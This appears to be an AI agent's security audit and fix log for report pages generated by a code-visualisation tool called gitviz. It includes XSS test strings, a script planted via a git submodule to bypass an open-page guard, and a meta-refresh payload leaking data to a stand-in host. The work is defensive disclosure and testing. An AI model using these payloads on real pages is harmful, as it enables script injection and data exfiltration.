# Phase 4 audit: report.html, compare.html, `gitviz open`, pruned design tokens (c9c11a3..5f118a0)

**Summary.** Escaping holds. Hostile text went into every repository-derived field I could reach: the repo folder name, paths, workspace folders, package names and versions, table, bucket, RPC and edge-function names, CI and Docker paths, test files, symlink names, unparsed files, finding titles and ids, and hand-edited snapshot fields. I ran it through real CLI scans and compares, then opened the pages from `file://` in Chromium, light and dark. No markup, handler, URL or script came out of it, and no request went anywhere but the page file. Fonts load from `data:` URLs, the theme switch works, rendering is deterministic apart from `scannedAt`, and the shell is about 101 KB. Every token in the CSS layers is reachable from `report.css`. The problems are in five areas:

- **`gitviz open`.** The "never open a page the repository tracks" guard has two bypasses (P4-1, P4-2).
- **Numbers and labels.** Some are wrong or misleading for the owner: the browser-table count, `.d.ts` counted as unknown-context code, compare "changed" lines that show no change, a "Files changed" count without conversions, and silently truncated evidence.
- **The map.** It draws a same-tier arrow, against spec §7.
- **CSP hashes.** They break on CRLF checkouts, the Git for Windows default.
- **Tests and documents.** The token-test port is weaker than Costing-model's, the hostile fixture itself is never rendered, and several documents are out of date.

There is also one pre-existing P1: `dirty` is true for a clean tree that holds a committed symlink, and the report now shows it as "with uncommitted changes".

**Commands run**
- `npm test`: **pass** (16 files, 223 tests). `npm run typecheck`: **pass**.
- `node audit4/build.ts`: builds a hostile repo whose folder name and files carry `"'><img onerror=…><svg onload=…>` and `</title></style></script><script>…`. Then CLI `scan --commit`, `scan` (working tree), `compare` of the two snapshot files, and `compare` of two commits. **All exit 0.**
- `node audit4/browse.cjs` (Playwright Chromium, offline, `file://`, light and dark) on both reports and the compare page:
  - **pass:** requests were only the page itself; no console errors or CSP violations; `window.__pwned` null; no `img`/`iframe`/`link`/`form`/`on*`/`style` attributes; 4 fonts `loaded`; the Dark, Light and Auto buttons set `data-scheme` and `gv-theme`.
- `node audit4/csp.cjs`, which puts markup into a copy of a page as if escaping had failed:
  - CSP blocked inline script, event handlers, inline style, `img`, stylesheet, prefetch, `iframe` and SVG `image`.
  - **`<meta http-equiv=refresh>` navigated to an external URL** (P4-13).
- Two CLI scans of the same commit give identical `report.html` apart from timestamps; size 125 KB with data, of which the shell is about 101 KB. **pass**
- `node audit4/reach.mjs`: 184 tokens defined, all 184 reachable from `report.css`. **pass**
- Mutation runs of `test/ui-tokens.test.ts` in a scratch copy (see P4-10).
- `audit4/checks.ts`, `more.ts`, `dirty.ts`, the `open` repros and the CRLF repro, quoted under each finding below.

(`audit4/` = `/tmp/claude-0/s/666849212187/scratchpad/audit4/`)

---

### P4-1 (P1): `gitviz open` opens a tracked page when given its path directly
**Where:** `src/cli.ts:192-197`, `src/open.ts:176-177`. `findRoot()` runs git with the `.html` file as its working directory, so git fails, `root` becomes null and `refuseTracked` returns without checking.

**Repro:**
- Repo `R` commits `.gitviz/x/report.html` and `docs/report.html`, both holding `<script>1</script>`.
- `gitviz open R/.gitviz/x/report.html --print` prints the path and exits 0. `gitviz open R/docs/report.html --print` does the same.
- Without `--print` it hands the file to `xdg-open`.
- For comparison, `gitviz open R/docs` and `gitviz open R/.gitviz` both refuse: "…is committed to the repository… Not opening it."

**Should:** Spec §2 says `open` refuses a page the repository tracks in git. Find the root from the page's folder, and refuse a tracked explicit page too.

### P4-2 (P1): `gitviz open` opens a page committed in a submodule at `.gitviz`
**Where:** `src/open.ts:176-183`. `git ls-files -- <rel>` in the outer repository doesn't list files inside a submodule. A committed `.gitviz` symlink is also followed with no check on the path's parts.

**Repro:**
- Repo `S` commits `zz/report.html` holding `<script>document.title="attacker"</script>`.
- Repo `R` runs `git submodule add S .gitviz`, then it is cloned with `git clone --recurse-submodules R C`.
- `gitviz open C --print` prints `…/C/.gitviz/zz/report.html` and exits 0.
- `git -C C ls-files -- .gitviz/zz/report.html` prints nothing.

The repository's own script then runs in the browser. This could be argued as P0 ("executing anything from a scanned repository"); it is graded P1 because it needs a submodule checkout and runs inside the browser sandbox.

**Should:** Refuse a page that is not plain gitviz output. Options:
- refuse when any path component is tracked or is a submodule (`ls-files --recurse-submodules`, or `git ls-files -s` on each parent);
- or refuse a `.gitviz` that is a symlink or a gitlink;
- or open only pages carrying gitviz's own marker.

### P4-3 (P1): "Supabase tables … used from browser code" undercounts with several Supabase projects
**Where:** `src/report/report.ts:21` and `:32`. `browserTables` is a set of `schema.name` strings, not table fact ids.

**Repro (`audit4/checks.ts` §4):**
- Setup: `apps/a/supabase` and `apps/b/supabase` each create `orders`, and each app's browser code (Vite `src/`) does `.from("orders").select()`.
- The Tables section lists two `public.orders` rows, both "Browser select".
- The tile says `Supabase tables 2 · 1 used from browser code`.
- The two rows, the two map boxes (both labelled `orders`) and their hover titles (`Table public.orders: …`) don't say which project each belongs to.

**Should:** Count distinct table facts (via the `accesses-table` relationships). Show each table's Supabase folder when there is more than one project.

### P4-4 (P2): Three definitions of "application file of unknown context" give different numbers on one page
**Where:**
- `src/report/map.ts:29,52`: ts/tsx/js/jsx only, a second copy of `isConversionEligible`.
- `src/report/report.ts:112` and `:161`: any `category: "source"`, including `.d.ts`.

**Repro (`audit4/checks.ts` §1):**
- Vite repo with `src/a.ts`, `src/types.d.ts`, `src/env.d.ts`, `scripts/tool.ts`.
- Map: "1 application file whose context gitviz couldn't tell is not drawn".
- "Not seen" panel: "3 application files whose context (browser, server or edge) couldn't be told".
- "Where application code runs": `Unknown 3`.

**Should:** One owner for "application code file" (`isConversionEligible`, from `computeMetrics`' module), used by all three. Spec §3 says `.d.ts` files have no context because nothing in them runs, so they shouldn't count as unknown-context application code.

### P4-5 (P2): Compare lists "changed" facts whose shown line doesn't change
**Where:** `src/report/compare-page.ts:256-276` (`factLine`). It leaves out the data that most often changes:
- `rls.policyCount`;
- a client's `keyEvidence`;
- a test file's `type` and `runner`;
- an RPC's `declaredIn`.

**Repro (`audit4/checks.ts` §2):**
- Policies go from 1 to 3, a test file loses its vitest import, and an env-name anon key becomes a literal publishable key.
- The page shows: `Table public.t Protected by policies → Table public.t Protected by policies` and `src/a.test.ts → src/a.test.ts`.
- A policy dropped by an agent would look identical on both sides.

**Should:** Show the policy count and every other field that can differ, so each "Changed" line shows what changed (spec §5: "RLS changes").

### P4-6 (P2): The "Files changed" headline leaves out converted files
**Where:** `src/report/compare-page.ts:307`.

**Repro:**
- Hostile compare (`work/out-c/compare.json`): `added: 2, converted: 1`.
- The tile says `Files changed 2 · 2 added · 0 removed · 0 modified · 0 renamed`, while the next tile says "1 file converted to TypeScript". Three files changed.

**Should:** Include conversions in the total and the sub-line.

### P4-7 (P2): The map draws an arrow inside one tier, and arrows run under the boxes of the tiers they cross
**Where:**
- `src/report/map.ts:107-109`: only `imports` inside a tier are skipped.
- `src/report/map.ts:197-203`: the geometry for an arrow that isn't forward.

**Repro (`audit4/checks.ts` §3):**
- Edge function `a` calls `functions.invoke("b")`.
- Edges: `[{"from":"edge:supabase/functions/a","to":"edge:supabase/functions/b","kind":"invokes"}]`.
- The path is `M788 77 C873 77 873 137 958 137`: it leaves `a`'s left side (x=788) and ends at `b`'s right side (+6), running across both boxes in the same column.

Separately, in the hostile report (`audit4/map-b.png`), the browser→"RPC functions" arrow runs under the Edge functions box, which reads as browser → edge function → RPC.

**Should:** Spec §7 says an arrow is drawn for each pair of boxes in different tiers. Skip same-tier edges of every kind, or route them visibly. Avoid drawing lines under boxes they don't connect to.

### P4-8 (P2): Inline scripts are hashed byte-for-byte, so a CRLF checkout blocks them with the page's own CSP
**Where:** `src/report/page.ts:71-78`. The HTML parser turns CRLF into LF before CSP hashes the script; Node hashes the raw file. There is no `.gitattributes`, and Git for Windows defaults to `core.autocrlf=true`; spec §2 names `explorer.exe`.

**Repro:**
- In a scratch copy, convert `design-system/theme.js` and `src/report/page.js` to CRLF and render a report.
- Chromium logs `Executing inline script violates … script-src 'sha256-…'` twice.
- Dark never applies: `data-scheme` is null and the background stays `rgb(247,246,242)` after clicking Dark.

**Should:** Normalise line endings before inlining and hashing, or pin `*.js text eol=lf`. Add a browser test that catches a hash mismatch.

### P4-9 (P2): Evidence and "Also involved" lists are cut at 50 without saying so
**Where:** `src/report/parts.ts:227,232`.

**Repro (`audit4/more.ts`):** a finding with 60 evidence entries renders 50 `<li>` and no "and N more". `pathList` (same file) does say how many more there are.

**Should:** Spec §7 says every finding expands to show its file:line evidence. Say how many were left out, as `pathList` does.

### P4-10 (P2): The token-test port is weaker than Costing-model's, and doesn't catch some raw values
**Where:** `test/ui-tokens.test.ts:27`.
- `used()` requires `var(--x)` closed straight after the name. Costing-model's (`/home/user/costing-model/test/ui-tokens.test.ts:28`) matches `var(--x` alone.
- The raw-value checks (`:28`, `:38`) miss named colours, `vw`/`ch` and unitless font weights.

**Repro (scratch copy, `npx vitest run test/ui-tokens.test.ts`):**

| Added to `report.css` | Result |
|---|---|
| `.muted { margin: var(--no-such-token, 0); }` | 12 passed |
| `.muted { margin: var(--no-such-token); }` (control) | fails "every token the report reads is defined" |
| `.muted { color: red; background: white; }` | 12 passed |
| `.muted { width: 50vw; max-width: 30ch; font-weight: 800; }` | 12 passed |

**Should:** Match `var\((--[a-z0-9-]+)` as the original does, and catch named colours and the other units, so the README's "never uses a raw colour, size … or font" is enforced.

### P4-11 (P2): The phase-4 done criterion and the page's real behaviour are not tested
**Where:** `test/report.test.ts`.
- "the hostile fixture renders safely" (`:108-118`) renders a one-file stand-in repo. Fixture 08 itself (symlinks, the 1.5 MB file, malformed TS, the JS config, the filter) is never rendered; `test/fixture-08-hostile.test.ts` has no HTML check.
- Nothing loads a page in a browser, so "Opens offline from `file://`" and the CSP hashes are checked only by recomputing them the same way the code does. That is how P4-8 got through.
- The size test (`:105`) allows 500 KB while spec §7 says about 110 KB.
- No test covers `open` with an explicit tracked `.html` path, or a submodule (P4-1, P4-2).

**Should:** Render the fixture 08 snapshot itself. Load both pages in Chromium (it is installed) and check requests, console and CSP. Tighten the budget. Add the two `open` cases.

### P4-12 (P2): Report wording that doesn't match the snapshot or the spec
**Where:** `src/report/labels.ts:306`, `src/report/labels.ts:253`, `src/report/report.ts:158-168`.
- **`LIMITATION_TEXT.excluded`.** It says "Left out on purpose (vendored code, …)". Vendored code is never `excluded`: `vendor/lib.js` goes into the inventory as `vendored` and gives no limitation (`audit4/more.ts`). `excluded` covers:
  - unusable paths;
  - submodules;
  - nested repositories;
  - non-files;
  - files over the 100,000-file cap (`src/analyse/files.ts:79,80,161,189,293`), which aren't "on purpose".
- **A sixth RLS label.** `rlsLabel` adds "Enabled, policies unknown" (`enabled: "yes"`, `policyCount: null`). Spec §3.3 lists five display states and doesn't define this one, and the label test (`test/report.test.ts:159`) doesn't cover it.
- **Unresolved imports and calls are only counted.** Spec §7 says the panel shows "the unresolved imports and calls, the application files of unknown context". The page gives two counts and no list, so the owner can't see which ones.

**Should:** Fix the wording. Add the sixth state to spec §3.3 or map it to one of the five. List the unresolved items and the unknown-context files, or change the spec.

### P4-13 (P2): Spec §7 claims more for the CSP than it gives
**Where:** `docs/04-v0.1-spec.md:314`: "so even text that escaped its escaping could neither run nor reach the network".

**Repro (`audit4/refresh.cjs`):**
- Put `<meta http-equiv="refresh" content="0;url=http://refresh.invalid/leak?repo=secret">` into a copy of a generated page.
- Chromium navigates; the final URL is `http://refresh.invalid/leak?repo=secret`, and the route handler saw the request.
- CSP doesn't cover navigation; `<a href>` clicks and `dns-prefetch` aren't covered either.

**Should:** Reword it: the CSP blocks scripts, styles and subresource loads, but not navigation. Escaping remains the only guard against navigation.

### P4-14 (P2): `design-system/README.md`'s layer table describes tokens that were pruned
**Where:** `design-system/README.md:11-13`. It names:
- `--accent`, which is not defined (only `--accent-text` and `--focus-ring`);
- "motion" tokens, which are gone;
- "accent candidates (`--swatch-*`)", though only steel is left;
- `--button-*` and `--field-*`, which don't exist (`grep` finds nothing).

**Should:** Describe what the files now hold (AGENTS.md P2).

### P4-15 (P2): AGENTS.md's raw-value rule conflicts with where this phase put new raw sizes and fonts
**Where:**
- `design-system/meaning.css:117-172` adds phase-4 `[gv]` raw sizes: `--type-display: 700 44px`, `--layout-*` (1180px, 960px…), `--line-width-chart: 2px`, `--control-badge: 22px`. Font family names live there too.
- `src/report/map.ts:155,220,224` has raw SVG geometry (`COL_W = 164`, `rx="8"`, `height="18"`) that no test checks.

AGENTS.md P2: "A raw colour, size or font outside `design-system/primitives.css`." The design-system README only forbids raw values in `report.css`.

**Should:** Either move raw sizes and fonts into `primitives.css`, or change AGENTS.md (an owner rule) to match the layering. Record which.

### P4-16 (P1, pre-existing, now shown on the report): a clean working tree with a committed symlink is `dirty: true`
**Where:** `src/analyse/files.ts:185`. `if (c.tracked) dirty = true` also fires for a symlink committed as a symlink. This came from the phase-1 fix.

**Repro (`audit4/dirty.ts`):**
- A repo with `a.ts` and a committed symlink `link` (to `/etc/hostname`, or to `a.ts`). `git status --porcelain` prints nothing.
- `scan()` gives `dirty: true`, and the report hero says "Working tree on … (with uncommitted changes)".

**Should:** Spec §2 says `dirty` means the content differs from HEAD. Set it only when HEAD's entry was not a symlink, or the link target changed.

---

## Suspected, not confirmed

- **Spec §7 rewritten without a recorded decision.** The tier changed from "hooks/lib" to "Shared code", and §7 gained new overview contents and a new size budget, with no entry in `docs/DECISIONS.md`. CLAUDE.md ("Ask, don't assume") may have required asking the owner first.
- **Map labels in non-Latin scripts.** `clip()` (`map.ts:157`) cuts by UTF-16 units and could split a surrogate pair in a label (shows U+FFFD). Not tried.
- **Bidi control characters.** Characters such as U+202E in a path are kept, so a page could show a file name reversed (for example a `.js` file shown as `.ts`). Not rendered and checked.
- **Raw package names in the summary.** The hero says "A @supabase/supabase-js + next + react + vite project", sorted alphabetically with test runners possible among the four. It may read oddly to a non-programmer; not a spec breach.

---

## Fixes (2026-12-16)

Each fix has a test that failed before it, unless the line says otherwise. Tests run: 241 passed, `tsc` clean.

| Finding | Fix | Test |
|---|---|---|
| P4-1 | `open` resolves the repository from the page's own folder, and refuses a page the repository tracks however it is named (`refuseForeign` in `src/open.ts`). | `audit-phase-4`: "refuses a tracked page given directly" |
| P4-2 | Each path component from the repository root to the page is checked: a symlink, or an ancestor git records as a path (a submodule or nested repository, mode 160000), is refused. | `audit-phase-4`: submodule at `.gitviz`; symlinked `.gitviz` |
| P4-3 | Browser use is counted per table fact (through the `accesses-table` relationships), not by name; with more than one Supabase project the table rows say which. | `audit-phase-4`: two projects, `orders` in each |
| P4-4 | The map, the context table and the "couldn't see" panel all use `isConversionEligible`. | `audit-phase-4`: one count in all three places |
| P4-5 | A changed fact shows the fields that changed (RLS label, policy count, version…) under its line; the table line shows the policy count. | `audit-phase-4`: policy count 1 → 3 |
| P4-6 | "Files changed" includes converted files and says how many. | `audit-phase-4`: tile total includes conversions |
| P4-7 | Links inside one tier, of any kind, are not drawn. An arrow that skips a tier runs along the gap between rows of boxes. | `audit-phase-4`: no same-tier edge; no straight run inside a box |
| P4-8 | The stylesheet and scripts are LF-normalised before hashing and inlining. | `audit-phase-4`: CRLF reader gives LF text and the LF hash |
| P4-9 | Lists over 50 show 50 and "and N more (all of them are in the snapshot)". | `audit-phase-4`: 60 evidence entries |
| P4-10 | `test/ui-tokens.test.ts` reads `var(--x, …)` as a use, and its `rawValues` check catches named colours, every length unit (vw, vh, ch…), numeric font weights, timings, easings and `var()` fallbacks. | The check's own cases in `ui-tokens` (failed first on a fallback; report.css passes) |
| P4-11 | Fixture 08's own snapshots (commit and working tree) and their comparison are rendered and checked with `expectSafe`. A Chromium test (`test/browser.test.ts`, skipped where Playwright is missing) loads both pages from `file://` in light and dark: no request, console message, script error or CSP violation, fonts loaded, the theme switch works. The size budget is 160 KB. The `open` cases are P4-1 and P4-2. | Coverage, not a bug: these passed at once. Each was shown to fail on a planted fault (escaping switched off; a `fetch` added to `page.js`). |
| P4-12 | "Excluded" wording names what it covers; RLS on with an unknown policy count is labelled "Unknown"; the "couldn't see" panel lists the unresolved imports and calls and the unknown-context files. | `audit-phase-4`: wording, `rlsLabel`, listed items |
| P4-13 | Spec §7 and `page.ts` say what the CSP stops (scripts, styles, loads) and what it doesn't (navigation), where escaping is the guard. | Documentation |
| P4-14 | `design-system/README.md`'s layer table describes what the files hold now. | Documentation |
| P4-15 | Owner decision D-9, "Move sizes to primitives": every size, line height, weight, letter spacing and font stack is a primitive; `meaning.css` only points at them; the map's SVG geometry comes from `--map-*` tokens through `resolveTokens`. AGENTS.md is unchanged. | `audit-phase-4`: no raw value in meaning or component (the check flags 64 in the previous `meaning.css`); map geometry follows the tokens and `map.ts` has no literal SVG sizes |
| P4-16 | A committed symlink is compared by its link text with HEAD's, never followed: unchanged is clean, retargeted is dirty. | `audit-phase-4`: clean symlink; changed target |
| Suspected: tier name | The tier is the `shared` context; its note now reads "hooks, lib: used by both sides", and spec §7 says so. Not a new decision. | — |
| Suspected: clip | `clip` counts code points, so a pair is never split. | `audit-phase-4` |
| Suspected: bidi | Bidirectional controls print as `[U+202E]`. | `audit-phase-4` |
| Suspected: package names | Left as is (not a spec breach). | — |

Also changed on the owner's request during the fixes: the coloured rule on a finding's left edge is gone (the status
badge already says fail or warning, in words). After the fixes, also on the owner's request ("fix the map, it looks
messy"): the map's arrows are routed at right angles through lanes and corridors, two-way links share one line,
boxes are ordered to keep links short, and arrowheads are 8 px. `test/map-layout.test.ts` checks fixtures 03, 05, 06
and a crowded map for runs through boxes, runs on top of each other, and counts covering boxes or counts (it failed
on the old curves); it also found that no safety test rendered a page with a map, which it now does.

Untested here: `open` actually launching a browser (the tests use `--print`), and Windows (`explorer.exe`, CRLF
checkouts are covered only through the reader).
